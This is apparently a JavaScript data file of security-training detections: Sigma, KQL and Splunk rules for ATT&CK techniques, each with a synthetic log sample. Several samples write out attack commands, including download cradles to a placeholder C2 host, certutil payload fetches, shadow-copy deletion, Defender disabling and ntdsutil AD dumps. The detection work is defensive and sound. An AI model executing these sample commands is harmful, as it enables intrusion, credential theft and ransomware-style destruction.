/* ============ Packaged training detections ============
   Every Sigma rule is checked with pySigma and converted with the Splunk backend; every KQL query is parsed with the Kusto parser.
   ls = Sigma logsource; det = Sigma detection block; corr = optional Sigma correlation (event_count) built on this rule.
   log tokens: {H} host prefix, {D} domain, {U} user, {C2} defanged C2 domain, {IP} test-net IP, {EXT} ransom extension */
const R=String.raw;
const DET={
 "T1566.001":{src:["email","filecreate"],lvl:"medium",pyr:"Artifact",ls:{product:"windows",category:"file_event"},
  det:R`selection:
    TargetFilename|contains: '\Content.Outlook\'
    TargetFilename|endswith:
        - '.iso'
        - '.img'
        - '.vhd'
        - '.lnk'
        - '.one'`,cond:"selection",fp:["Legitimate disk images mailed by IT; baseline senders"],
  kql:R`DeviceFileEvents
| where FolderPath has @"\Content.Outlook\"
| where FileName endswith ".iso" or FileName endswith ".img" or FileName endswith ".vhd" or FileName endswith ".lnk" or FileName endswith ".one"
| project Timestamp, DeviceName, InitiatingProcessAccountName, FolderPath, FileName`,
  spl:R`index=sysmon EventCode=11 TargetFilename="*Content.Outlook*" (TargetFilename="*.iso" OR TargetFilename="*.img" OR TargetFilename="*.vhd" OR TargetFilename="*.lnk" OR TargetFilename="*.one")
| table _time, Computer, User, TargetFilename`,
  log:"Sysmon EID11 FileCreate | Computer: {H}-WKS-07.{D} | Image: C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE | TargetFilename: C:\\Users\\{U}\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\Q3K1\\Q3_Budget_Review.iso"},
 "T1204.002":{src:["proc","edr"],lvl:"high",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection_parent:
    ParentImage|endswith:
        - '\WINWORD.EXE'
        - '\EXCEL.EXE'
        - '\POWERPNT.EXE'
        - '\OUTLOOK.EXE'
selection_child:
    Image|endswith:
        - '\powershell.exe'
        - '\cmd.exe'
        - '\wscript.exe'
        - '\cscript.exe'
        - '\mshta.exe'
        - '\rundll32.exe'`,cond:"all of selection_*",fp:["Office add-ins that launch scripts; baseline by command line"],
  kql:R`DeviceProcessEvents
| where InitiatingProcessFileName in~ ("winword.exe","excel.exe","powerpnt.exe","outlook.exe")
| where FileName in~ ("powershell.exe","cmd.exe","wscript.exe","cscript.exe","mshta.exe","rundll32.exe")
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, FileName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 (ParentImage="*WINWORD.EXE" OR ParentImage="*EXCEL.EXE" OR ParentImage="*POWERPNT.EXE" OR ParentImage="*OUTLOOK.EXE") (Image="*powershell.exe" OR Image="*cmd.exe" OR Image="*wscript.exe" OR Image="*cscript.exe" OR Image="*mshta.exe" OR Image="*rundll32.exe")
| table _time, Computer, User, ParentImage, Image, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-WKS-12.{D} | ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE | Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe | CommandLine: powershell -nop -w hidden -c \"iwr hxxps://{C2}/a -o $env:TEMP\\a.dll\""},
 "T1059.001":{src:["ps","proc"],lvl:"high",pyr:"TTP",ls:{product:"windows",category:"ps_script"},
  det:R`selection:
    ScriptBlockText|contains:
        - 'FromBase64String'
        - 'DownloadString'
        - 'IEX ('
        - 'IEX('
        - 'Reflection.Assembly]::Load'`,cond:"selection",fp:["Admin and DevOps automation; baseline signed scripts"],
  kql:R`DeviceEvents
| where ActionType == "PowerShellCommand"
| extend Command = tostring(parse_json(AdditionalFields).Command)
| where Command has_any ("FromBase64String","DownloadString","Reflection.Assembly") or Command contains "IEX (" or Command contains "IEX("
| project Timestamp, DeviceName, InitiatingProcessAccountName, Command`,
  spl:R`index=wineventlog source="XmlWinEventLog:Microsoft-Windows-PowerShell/Operational" EventCode=4104 (ScriptBlockText="*FromBase64String*" OR ScriptBlockText="*DownloadString*" OR ScriptBlockText="*IEX (*" OR ScriptBlockText="*IEX(*" OR ScriptBlockText="*Reflection.Assembly]::Load*")
| table _time, Computer, UserID, ScriptBlockText`,
  log:"PowerShell EID4104 | Computer: {H}-WKS-04.{D} | User: {U} | ScriptBlockText: IEX (New-Object Net.WebClient).DownloadString('hxxps://{C2}/s')"},
 "T1053.005":{src:["winsec","proc"],lvl:"medium",pyr:"TTP",ls:{product:"windows",service:"security"},
  det:R`selection:
    EventID: 4698
    TaskContent|contains:
        - '\ProgramData\'
        - '\Users\Public\'
        - '\AppData\Local\Temp\'
        - 'powershell'`,cond:"selection",fp:["Software updaters that install tasks from ProgramData"],
  kql:R`SecurityEvent
| where EventID == 4698
| extend TaskName = extract(@"<Data Name=""TaskName"">([^<]+)<", 1, EventData), TaskContent = extract(@"<Data Name=""TaskContent"">([\s\S]*?)</Data>", 1, EventData)
| where TaskContent has_any (@"\ProgramData\", @"\Users\Public\", @"\AppData\Local\Temp\", "powershell")
| project TimeGenerated, Computer, SubjectUserName, TaskName`,
  spl:R`index=wineventlog source="XmlWinEventLog:Security" EventCode=4698 (TaskContent="*ProgramData*" OR TaskContent="*Users*Public*" OR TaskContent="*AppData*Local*Temp*" OR TaskContent="*powershell*")
| table _time, Computer, SubjectUserName, TaskName`,
  log:"Security EID4698 | Computer: {H}-SRV-02.{D} | SubjectUserName: svc_backup | TaskName: \\SysHealthUpdate | TaskContent: <Exec><Command>C:\\ProgramData\\svc\\upd.exe</Command></Exec>"},
 "T1547.001":{src:["reg","edr"],lvl:"medium",pyr:"TTP",ls:{product:"windows",category:"registry_set"},
  det:R`selection:
    TargetObject|contains:
        - '\CurrentVersion\Run\'
        - '\CurrentVersion\RunOnce\'
    Details|contains:
        - '\Users\Public\'
        - '\ProgramData\'
        - '\AppData\Local\Temp\'`,cond:"selection",fp:["Per-user installers writing to ProgramData"],
  kql:R`DeviceRegistryEvents
| where ActionType == "RegistryValueSet"
| where RegistryKey has @"\CurrentVersion\Run"
| where RegistryValueData has_any (@"\Users\Public\", @"\ProgramData\", @"\AppData\Local\Temp\")
| project Timestamp, DeviceName, RegistryKey, RegistryValueName, RegistryValueData`,
  spl:R`index=sysmon EventCode=13 TargetObject="*CurrentVersion*Run*" (Details="*Users*Public*" OR Details="*ProgramData*" OR Details="*AppData*Local*Temp*")
| table _time, Computer, TargetObject, Details`,
  log:"Sysmon EID13 RegistryValueSet | Computer: {H}-WKS-07.{D} | TargetObject: HKU\\S-1-5-21-1004\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync | Details: C:\\Users\\Public\\od.exe"},
 "T1055":{src:["edr","procaccess"],lvl:"high",pyr:"TTP",ls:{product:"windows",category:"create_remote_thread"},
  det:R`selection:
    TargetImage|endswith:
        - '\explorer.exe'
        - '\svchost.exe'
        - '\rundll32.exe'
        - '\dllhost.exe'
filter:
    SourceImage|startswith:
        - 'C:\Windows\System32\'
        - 'C:\Program Files\'`,cond:"selection and not filter",fp:["Security and accessibility software that injects"],
  kql:R`DeviceEvents
| where ActionType == "CreateRemoteThreadApiCall"
| where FileName in~ ("explorer.exe","svchost.exe","rundll32.exe","dllhost.exe")
| where not(InitiatingProcessFolderPath startswith @"c:\windows\system32\" or InitiatingProcessFolderPath startswith @"c:\program files\")
| project Timestamp, DeviceName, InitiatingProcessFolderPath, FileName`,
  spl:R`index=sysmon EventCode=8 (TargetImage="*explorer.exe" OR TargetImage="*svchost.exe" OR TargetImage="*rundll32.exe" OR TargetImage="*dllhost.exe") NOT (SourceImage="C:*Windows*System32*" OR SourceImage="C:*Program Files*")
| table _time, Computer, SourceImage, TargetImage`,
  log:"Sysmon EID8 CreateRemoteThread | Computer: {H}-SRV-05.{D} | SourceImage: C:\\ProgramData\\Lenovo\\vantage.exe | TargetImage: C:\\Windows\\System32\\dllhost.exe | StartFunction: -"},
 "T1003.001":{src:["procaccess","edr"],lvl:"high",pyr:"TTP",ls:{product:"windows",category:"process_access"},
  det:R`selection:
    TargetImage|endswith: '\lsass.exe'
    GrantedAccess:
        - '0x1010'
        - '0x1410'
        - '0x1fffff'
        - '0x1438'
filter:
    SourceImage|startswith:
        - 'C:\Windows\System32\'
        - 'C:\Program Files\'`,cond:"selection and not filter",fp:["EDR, backup and password-management agents; allowlist by signer"],
  kql:R`DeviceEvents
| where ActionType == "OpenProcessApiCall"
| where FileName =~ "lsass.exe"
| where not(InitiatingProcessFolderPath startswith @"c:\windows\system32\" or InitiatingProcessFolderPath startswith @"c:\program files\")
| project Timestamp, DeviceName, InitiatingProcessAccountName, InitiatingProcessFolderPath`,
  spl:R`index=sysmon EventCode=10 TargetImage="*lsass.exe" GrantedAccess IN ("0x1010","0x1410","0x1fffff","0x1438") NOT (SourceImage="C:*Windows*System32*" OR SourceImage="C:*Program Files*")
| table _time, Computer, SourceImage, GrantedAccess`,
  log:"Sysmon EID10 ProcessAccess | Computer: {H}-SRV-03.{D} | SourceImage: C:\\Users\\Public\\perf.exe | TargetImage: C:\\Windows\\System32\\lsass.exe | GrantedAccess: 0x1010"},
 "T1003.003":{src:["proc","edr"],lvl:"high",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection_ntdsutil:
    Image|endswith: '\ntdsutil.exe'
    CommandLine|contains: 'ifm'
selection_vss:
    Image|endswith: '\vssadmin.exe'
    CommandLine|contains: 'create shadow'`,cond:"1 of selection_*",fp:["Documented AD backups or DC promotion from media"],
  kql:R`DeviceProcessEvents
| where (FileName =~ "ntdsutil.exe" and ProcessCommandLine has "ifm") or (FileName =~ "vssadmin.exe" and ProcessCommandLine has "create shadow")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 ((Image="*ntdsutil.exe" CommandLine="*ifm*") OR (Image="*vssadmin.exe" CommandLine="*create shadow*"))
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-DC-01.{D} | Image: C:\\Windows\\System32\\ntdsutil.exe | CommandLine: ntdsutil \"ac i ntds\" \"ifm\" \"create full C:\\ProgramData\\temp\" q q"},
 "T1558.003":{src:["kerb"],lvl:"medium",pyr:"TTP",ls:{product:"windows",service:"security"},
  det:R`selection:
    EventID: 4769
    TicketEncryptionType: '0x17'
filter:
    ServiceName|endswith: '$'`,cond:"selection and not filter",fp:["Legacy applications that still require RC4"],
  corr:{name:"Burst of RC4 service tickets from one client",group:["IpAddress"],timespan:"10m",gte:10},
  kql:R`SecurityEvent
| where EventID == 4769
| extend ServiceName = extract(@"<Data Name=""ServiceName"">([^<]+)<", 1, EventData), Enc = extract(@"<Data Name=""TicketEncryptionType"">([^<]+)<", 1, EventData), Client = extract(@"<Data Name=""IpAddress"">([^<]+)<", 1, EventData)
| where Enc == "0x17" and not(ServiceName endswith "$")
| summarize Services = dcount(ServiceName) by Client, bin(TimeGenerated, 10m)
| where Services >= 10`,
  spl:R`index=wineventlog source="XmlWinEventLog:Security" EventCode=4769 TicketEncryptionType=0x17 NOT ServiceName="*$"
| bin _time span=10m
| stats dc(ServiceName) as services by _time, IpAddress
| where services>=10`,
  log:"Security EID4769 | Computer: {H}-DC-01.{D} | TargetUserName: {U} | ServiceName: svc_sqlreport | TicketEncryptionType: 0x17 | IpAddress: ::ffff:10.20.4.31"},
 "T1021.001":{src:["logon","netcon"],lvl:"medium",pyr:"TTP",ls:{product:"windows",service:"security"},
  det:R`selection:
    EventID: 4624
    LogonType: 10
filter_jump:
    WorkstationName|startswith: 'PAW-'`,cond:"selection and not filter_jump",fp:["Admins using RDP from approved jump hosts; tune the filter to your PAW naming"],
  kql:R`SecurityEvent
| where EventID == 4624 and LogonType == 10
| where not(WorkstationName startswith "PAW-")
| project TimeGenerated, Computer, TargetUserName, WorkstationName, IpAddress`,
  spl:R`index=wineventlog source="XmlWinEventLog:Security" EventCode=4624 LogonType=10 NOT WorkstationName="PAW-*"
| table _time, Computer, TargetUserName, WorkstationName, IpAddress`,
  log:"Security EID4624 | Computer: {H}-SRV-02.{D} | TargetUserName: adm_{U} | LogonType: 10 | WorkstationName: {H}-WKS-12 | IpAddress: 10.20.4.31"},
 "T1021.002":{src:["winsec","logon"],lvl:"high",pyr:"TTP",ls:{product:"windows",service:"security"},
  det:R`selection:
    EventID: 5145
    ShareName|endswith:
        - '\ADMIN$'
        - '\C$'
    RelativeTargetName|endswith:
        - '.exe'
        - '.dll'
        - '.bat'
        - '.ps1'`,cond:"selection",fp:["Software deployment systems copying installers"],
  kql:R`SecurityEvent
| where EventID == 5145
| where ShareName endswith @"\ADMIN$" or ShareName endswith @"\C$"
| where RelativeTargetName endswith ".exe" or RelativeTargetName endswith ".dll" or RelativeTargetName endswith ".bat" or RelativeTargetName endswith ".ps1"
| project TimeGenerated, Computer, SubjectUserName, IpAddress, ShareName, RelativeTargetName`,
  spl:R`index=wineventlog source="XmlWinEventLog:Security" EventCode=5145 (ShareName="*ADMIN$" OR ShareName="*C$") (RelativeTargetName="*.exe" OR RelativeTargetName="*.dll" OR RelativeTargetName="*.bat" OR RelativeTargetName="*.ps1")
| table _time, Computer, SubjectUserName, IpAddress, ShareName, RelativeTargetName`,
  log:"Security EID5145 | Computer: {H}-SRV-07.{D} | SubjectUserName: adm_{U} | IpAddress: 10.20.4.31 | ShareName: \\\\*\\ADMIN$ | RelativeTargetName: tmp\\svcupd.exe"},
 "T1550.002":{src:["logon"],lvl:"high",pyr:"TTP",ls:{product:"windows",service:"security"},
  det:R`selection:
    EventID: 4624
    LogonType: 9
    LogonProcessName: 'seclogo'
    AuthenticationPackageName: 'Negotiate'`,cond:"selection",fp:["runas /netonly used by administrators"],
  kql:R`SecurityEvent
| where EventID == 4624 and LogonType == 9
| where LogonProcessName has "seclogo" and AuthenticationPackageName == "Negotiate"
| project TimeGenerated, Computer, SubjectUserName, TargetUserName`,
  spl:R`index=wineventlog source="XmlWinEventLog:Security" EventCode=4624 LogonType=9 LogonProcessName="seclogo*" AuthenticationPackageName=Negotiate
| table _time, Computer, SubjectUserName, TargetUserName`,
  log:"Security EID4624 | Computer: {H}-WKS-12.{D} | SubjectUserName: {U} | LogonType: 9 | LogonProcessName: seclogo | AuthenticationPackageName: Negotiate"},
 "T1047":{src:["proc","edr"],lvl:"medium",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection:
    ParentImage|endswith: '\WmiPrvSE.exe'
    Image|endswith:
        - '\cmd.exe'
        - '\powershell.exe'
        - '\rundll32.exe'`,cond:"selection",fp:["Management agents that run scripts via WMI"],
  kql:R`DeviceProcessEvents
| where InitiatingProcessFileName =~ "wmiprvse.exe"
| where FileName in~ ("cmd.exe","powershell.exe","rundll32.exe")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 ParentImage="*WmiPrvSE.exe" (Image="*cmd.exe" OR Image="*powershell.exe" OR Image="*rundll32.exe")
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-SRV-09.{D} | ParentImage: C:\\Windows\\System32\\wbem\\WmiPrvSE.exe | Image: C:\\Windows\\System32\\cmd.exe | CommandLine: cmd.exe /Q /c cd \\ 1> \\\\127.0.0.1\\ADMIN$\\__1700 2>&1"},
 "T1021.006":{src:["proc","logon"],lvl:"medium",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection:
    ParentImage|endswith: '\wsmprovhost.exe'
    Image|endswith:
        - '\cmd.exe'
        - '\powershell.exe'
        - '\rundll32.exe'
        - '\certutil.exe'`,cond:"selection",fp:["Configuration-management tools using PowerShell remoting"],
  kql:R`DeviceProcessEvents
| where InitiatingProcessFileName =~ "wsmprovhost.exe"
| where FileName in~ ("cmd.exe","powershell.exe","rundll32.exe","certutil.exe")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 ParentImage="*wsmprovhost.exe" (Image="*cmd.exe" OR Image="*powershell.exe" OR Image="*rundll32.exe" OR Image="*certutil.exe")
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-SRV-04.{D} | ParentImage: C:\\Windows\\System32\\wsmprovhost.exe | Image: C:\\Windows\\System32\\cmd.exe | CommandLine: cmd /c whoami /all"},
 "T1543.003":{src:["svc","driver"],lvl:"high",pyr:"TTP",ls:{product:"windows",service:"system"},
  det:R`selection:
    Provider_Name: 'Service Control Manager'
    EventID: 7045
    ServiceType: 'kernel mode driver'
    ImagePath|contains:
        - '\Users\'
        - '\ProgramData\'
        - '\Temp\'
        - '\Windows\Tasks\'`,cond:"selection",fp:["Hardware utilities installing drivers from temp folders"],
  kql:R`Event
| where EventLog == "System" and EventID == 7045
| where RenderedDescription has "kernel mode driver"
| where RenderedDescription has_any (@"\Users\", @"\ProgramData\", @"\Temp\", @"\Windows\Tasks\")
| project TimeGenerated, Computer, RenderedDescription`,
  spl:R`index=wineventlog source="XmlWinEventLog:System" EventCode=7045 ServiceType="kernel mode driver" (ImagePath="*Users*" OR ImagePath="*ProgramData*" OR ImagePath="*Temp*" OR ImagePath="*Windows*Tasks*")
| table _time, Computer, ServiceName, ImagePath`,
  log:"System EID7045 | Computer: {H}-SRV-03.{D} | ServiceName: rtcsvc | ImagePath: \\??\\C:\\ProgramData\\rtc\\RTCore64.sys | ServiceType: kernel mode driver | StartType: demand start"},
 "T1068":{src:["driver","edr"],lvl:"high",pyr:"Tool",ls:{product:"windows",category:"driver_load"},
  det:R`selection_path:
    ImageLoaded|contains:
        - '\ProgramData\'
        - '\Users\Public\'
        - '\AppData\Local\Temp\'
selection_known:
    ImageLoaded|endswith:
        - '\RTCore64.sys'
        - '\DBUtil_2_3.sys'
        - '\gdrv.sys'
        - '\mhyprot2.sys'
        - '\procexp152.sys'`,cond:"1 of selection_*",fp:["Overclocking and vendor diagnostic tools; enable the Microsoft vulnerable-driver blocklist"],
  kql:R`DeviceEvents
| where ActionType == "DriverLoad"
| where FolderPath has_any (@"\ProgramData\", @"\Users\Public\", @"\AppData\Local\Temp\") or FileName in~ ("RTCore64.sys","DBUtil_2_3.sys","gdrv.sys","mhyprot2.sys","procexp152.sys")
| project Timestamp, DeviceName, FolderPath, FileName, SHA256`,
  spl:R`index=sysmon EventCode=6 (ImageLoaded="*ProgramData*" OR ImageLoaded="*Users*Public*" OR ImageLoaded="*AppData*Local*Temp*" OR ImageLoaded="*RTCore64.sys" OR ImageLoaded="*DBUtil_2_3.sys" OR ImageLoaded="*gdrv.sys" OR ImageLoaded="*mhyprot2.sys" OR ImageLoaded="*procexp152.sys")
| table _time, Computer, ImageLoaded, Signature, Hashes`,
  log:"Sysmon EID6 DriverLoad | Computer: {H}-SRV-03.{D} | ImageLoaded: C:\\ProgramData\\rtc\\RTCore64.sys | Signed: true | SignatureStatus: Valid"},
 "T1685":{src:["edr","proc"],lvl:"high",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection_mp:
    CommandLine|contains:
        - 'Set-MpPreference -DisableRealtimeMonitoring'
        - 'Add-MpPreference -ExclusionPath C:\'
selection_sc:
    Image|endswith: '\sc.exe'
    CommandLine|contains|all:
        - 'stop'
        - 'WinDefend'`,cond:"1 of selection_*",fp:["Troubleshooting by endpoint engineering; require a change ticket"],
  kql:R`DeviceProcessEvents
| where ProcessCommandLine has_any ("Set-MpPreference -DisableRealtimeMonitoring", @"Add-MpPreference -ExclusionPath C:\") or (FileName =~ "sc.exe" and ProcessCommandLine has "stop" and ProcessCommandLine has "WinDefend")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 (CommandLine="*Set-MpPreference -DisableRealtimeMonitoring*" OR CommandLine="*Add-MpPreference -ExclusionPath C:*" OR (Image="*sc.exe" CommandLine="*stop*" CommandLine="*WinDefend*"))
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-SRV-03.{D} | Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe | CommandLine: powershell Set-MpPreference -DisableRealtimeMonitoring $true"},
 "T1685.005":{src:["winsec"],lvl:"high",pyr:"TTP",ls:{product:"windows",service:"security"},
  det:R`selection:
    EventID: 1102`,cond:"selection",fp:["Documented log rotation on systems without forwarding"],
  kql:R`SecurityEvent
| where EventID == 1102
| project TimeGenerated, Computer, Activity
| union (Event | where EventLog == "System" and EventID == 104 | project TimeGenerated, Computer, Activity = RenderedDescription)`,
  spl:R`index=wineventlog ((source="XmlWinEventLog:Security" EventCode=1102) OR (source="XmlWinEventLog:System" EventCode=104))
| table _time, Computer, EventCode, SubjectUserName`,
  log:"Security EID1102 | Computer: {H}-SRV-02.{D} | SubjectUserName: adm_{U} | Message: The audit log was cleared."},
 "T1490":{src:["proc","edr"],lvl:"critical",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection_vss:
    Image|endswith: '\vssadmin.exe'
    CommandLine|contains|all:
        - 'delete'
        - 'shadows'
selection_wmic:
    Image|endswith: '\WMIC.exe'
    CommandLine|contains|all:
        - 'shadowcopy'
        - 'delete'
selection_wbadmin:
    Image|endswith: '\wbadmin.exe'
    CommandLine|contains: 'delete catalog'
selection_bcd:
    Image|endswith: '\bcdedit.exe'
    CommandLine|contains: 'recoveryenabled no'`,cond:"1 of selection_*",fp:["Rare: backup administrators resizing storage"],
  kql:R`DeviceProcessEvents
| where (FileName =~ "vssadmin.exe" and ProcessCommandLine has "delete" and ProcessCommandLine has "shadows")
    or (FileName =~ "wmic.exe" and ProcessCommandLine has "shadowcopy" and ProcessCommandLine has "delete")
    or (FileName =~ "wbadmin.exe" and ProcessCommandLine has "delete catalog")
    or (FileName =~ "bcdedit.exe" and ProcessCommandLine has "recoveryenabled no")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 ((Image="*vssadmin.exe" CommandLine="*delete*" CommandLine="*shadows*") OR (Image="*WMIC.exe" CommandLine="*shadowcopy*" CommandLine="*delete*") OR (Image="*wbadmin.exe" CommandLine="*delete catalog*") OR (Image="*bcdedit.exe" CommandLine="*recoveryenabled no*"))
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-SRV-07.{D} | Image: C:\\Windows\\System32\\vssadmin.exe | CommandLine: vssadmin.exe delete shadows /all /quiet"},
 "T1489":{src:["proc","svc"],lvl:"high",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection_img:
    Image|endswith:
        - '\net.exe'
        - '\net1.exe'
        - '\sc.exe'
        - '\taskkill.exe'
selection_target:
    CommandLine|contains:
        - 'MSSQL'
        - 'SQLWriter'
        - 'Veeam'
        - 'BackupExec'
        - 'MSExchange'
selection_verb:
    CommandLine|contains:
        - ' stop '
        - '/IM '`,cond:"all of selection_*",fp:["Planned maintenance; correlate with change windows"],
  kql:R`DeviceProcessEvents
| where FileName in~ ("net.exe","net1.exe","sc.exe","taskkill.exe")
| where ProcessCommandLine has_any ("MSSQL","SQLWriter","Veeam","BackupExec","MSExchange")
| where ProcessCommandLine contains " stop " or ProcessCommandLine contains "/IM "
| summarize Commands = count() by DeviceName, AccountName, bin(Timestamp, 5m)`,
  spl:R`index=sysmon EventCode=1 (Image="*net.exe" OR Image="*net1.exe" OR Image="*sc.exe" OR Image="*taskkill.exe") (CommandLine="*MSSQL*" OR CommandLine="*SQLWriter*" OR CommandLine="*Veeam*" OR CommandLine="*BackupExec*" OR CommandLine="*MSExchange*") (CommandLine="* stop *" OR CommandLine="*/IM *")
| bin _time span=5m
| stats count by _time, Computer, User`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-SRV-07.{D} | Image: C:\\Windows\\System32\\net.exe | CommandLine: net stop \"Veeam Backup Service\" /y"},
 "T1486":{src:["filecreate","edr"],lvl:"critical",pyr:"Artifact",ls:{product:"windows",category:"file_event"},
  det:R`selection:
    TargetFilename|endswith: '.{EXT}'`,cond:"selection",fp:["None expected for this synthetic extension"],
  corr:{name:"Mass creation of encrypted files on one host",group:["Computer"],timespan:"5m",gte:100},
  kql:R`DeviceFileEvents
| where FileName endswith ".{EXT}"
| summarize Files = count() by DeviceName, bin(Timestamp, 5m)
| where Files >= 100`,
  spl:R`index=sysmon EventCode=11 TargetFilename="*.{EXT}"
| bin _time span=5m
| stats count as files by _time, Computer
| where files>=100`,
  log:"Sysmon EID11 FileCreate | Computer: {H}-SRV-07.{D} | Image: C:\\ProgramData\\{EXT}\\enc.exe | TargetFilename: D:\\Shares\\Finance\\FY26_forecast.xlsx.{EXT}"},
 "T1560.001":{src:["proc","edr"],lvl:"medium",pyr:"Tool",ls:{product:"windows",category:"process_creation"},
  det:R`selection_img:
    Image|endswith:
        - '\7z.exe'
        - '\7za.exe'
        - '\rar.exe'
        - '\WinRAR.exe'
selection_args:
    CommandLine|contains:
        - ' -p'
        - ' -hp'
selection_action:
    CommandLine|contains: ' a '`,cond:"all of selection_*",fp:["Users protecting archives for legitimate transfer"],
  kql:R`DeviceProcessEvents
| where FileName in~ ("7z.exe","7za.exe","rar.exe","winrar.exe")
| where ProcessCommandLine contains " a " and (ProcessCommandLine contains " -p" or ProcessCommandLine contains " -hp")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 (Image="*7z.exe" OR Image="*7za.exe" OR Image="*rar.exe" OR Image="*WinRAR.exe") CommandLine="* a *" (CommandLine="* -p*" OR CommandLine="* -hp*")
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-SRV-07.{D} | Image: C:\\ProgramData\\7za.exe | CommandLine: 7za.exe a -mx1 -pInfinity99 C:\\ProgramData\\b\\fin.7z D:\\Shares\\Finance"},
 "T1567.002":{src:["proxy","fw"],lvl:"high",pyr:"Tool",ls:{category:"proxy"},
  det:R`selection_tool:
    c-useragent|startswith: 'rclone/'
selection_volume:
    cs-method:
        - 'PUT'
        - 'POST'
    cs-bytes|gte: 104857600`,cond:"1 of selection_*",fp:["Sanctioned backup or media uploads; allowlist destinations"],
  kql:R`CommonSecurityLog
| where RequestMethod in ("PUT","POST")
| where RequestClientApplication startswith "rclone/" or SentBytes >= 104857600
| project TimeGenerated, SourceIP, SourceUserName, DestinationHostName, RequestClientApplication, SentBytes`,
  spl:R`index=proxy (http_user_agent="rclone/*" OR ((http_method=PUT OR http_method=POST) bytes_out>=104857600))
| stats sum(bytes_out) as bytes_out by src, user, dest_host, http_user_agent`,
  log:"Proxy | src: 10.20.7.15 | user: svc_backup | method: PUT | host: storage-bucket[.]example | user-agent: rclone/v1.6x | cs-bytes: 268435456"},
 "T1041":{src:["fw","nsm"],lvl:"medium",pyr:"Artifact",ls:{category:"firewall"},
  det:R`selection:
    action: 'allow'
    dst_port: 443
    bytes_out|gte: 500000000`,cond:"selection",fp:["Backups and software updates to known destinations"],
  kql:R`CommonSecurityLog
| where DeviceAction in~ ("allow","accept") and DestinationPort == 443
| where SentBytes >= 500000000
| project TimeGenerated, SourceIP, DestinationIP, SentBytes`,
  spl:R`index=firewall action=allowed dest_port=443 bytes_out>=500000000
| table _time, src_ip, dest_ip, bytes_out`,
  log:"Firewall | action: allow | src_ip: 10.20.7.15 | dst_ip: {IP} | dst_port: 443 | bytes_out: 734003200 | duration: 5400s"},
 "T1071.004":{src:["dns","nsm"],lvl:"medium",pyr:"TTP",ls:{category:"dns"},
  det:R`selection:
    query|re: '^[a-z0-9]{30,}\.'`,cond:"selection",fp:["CDN and anti-malware lookups with long hashes in labels; allowlist parents"],
  corr:{name:"High volume of long DNS labels from one client",group:["src_ip"],timespan:"10m",gte:200},
  kql:R`DnsEvents
| where Name matches regex @"^[a-z0-9]{30,}\."
| summarize Queries = count() by ClientIP, bin(TimeGenerated, 10m)
| where Queries >= 200`,
  spl:R`index=dns
| regex query="^[a-z0-9]{30,}\."
| bin _time span=10m
| stats count by _time, src_ip
| where count>=200`,
  log:"DNS | src_ip: 10.20.4.31 | query: m5xg2ylpn5zgk3tfmfxgsy3v0a9b8c7d.t.{C2} | qtype: TXT | rcode: NOERROR"},
 "T1105":{src:["proc","proxy"],lvl:"high",pyr:"TTP",ls:{product:"windows",category:"process_creation"},
  det:R`selection_certutil:
    Image|endswith: '\certutil.exe'
    CommandLine|contains: 'urlcache'
selection_bits:
    Image|endswith: '\bitsadmin.exe'
    CommandLine|contains: '/transfer'`,cond:"1 of selection_*",fp:["Rare legitimate certificate retrieval"],
  kql:R`DeviceProcessEvents
| where (FileName =~ "certutil.exe" and ProcessCommandLine has "urlcache") or (FileName =~ "bitsadmin.exe" and ProcessCommandLine has "/transfer")
| project Timestamp, DeviceName, AccountName, ProcessCommandLine`,
  spl:R`index=sysmon EventCode=1 ((Image="*certutil.exe" CommandLine="*urlcache*") OR (Image="*bitsadmin.exe" CommandLine="*/transfer*"))
| table _time, Computer, User, CommandLine`,
  log:"Sysmon EID1 ProcessCreate | Computer: {H}-WKS-04.{D} | Image: C:\\Windows\\System32\\certutil.exe | CommandLine: certutil -urlcache -split -f hxxps://{C2}/u.bin C:\\ProgramData\\u.exe"},
 "T1219":{src:["edr","proc"],lvl:"medium",pyr:"Tool",ls:{product:"windows",category:"process_creation"},
  det:R`selection:
    Image|endswith:
        - '\AnyDesk.exe'
        - '\ScreenConnect.ClientService.exe'
        - '\AteraAgent.exe'
        - '\TeamViewer.exe'
        - '\rustdesk.exe'
        - '\SplashtopStreamer.exe'
filter_sanctioned:
    Image|startswith: 'C:\Program Files\Sanctioned\'`,cond:"selection and not filter_sanctioned",fp:["Sanctioned remote-support tools; maintain an allowlist"],
  kql:R`DeviceProcessEvents
